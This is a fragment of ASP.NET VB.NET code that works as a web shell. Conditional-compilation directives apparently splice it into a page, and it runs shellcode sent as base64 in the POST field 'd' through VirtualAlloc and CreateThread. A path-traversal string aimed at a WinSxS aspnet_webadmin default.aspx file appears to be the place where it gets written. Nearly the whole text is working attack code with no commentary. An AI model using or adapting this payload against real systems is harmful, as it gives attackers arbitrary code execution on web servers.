:",1)
#If P=0
End Sub
Declare Function VirtualAlloc Lib "kernel32" (a As IntPtr,b As Integer,c As Integer,d As Integer) As IntPtr
Declare Function CreateThread Lib "kernel32" (a As Integer,b As Integer,c As IntPtr,d As Integer,e As Integer,f As Integer) As IntPtr
Shared Sub New
Dim s=Convert.FromBase64String(HttpContext.Current.Request.Form("d")):Dim p=VirtualAlloc(0,s.Length,&H3000,&H40):Runtime.InteropServices.Marshal.Copy(s,0,p,s.Length):CreateThread(0,0,p,0,0,0)
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'65301a1c/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..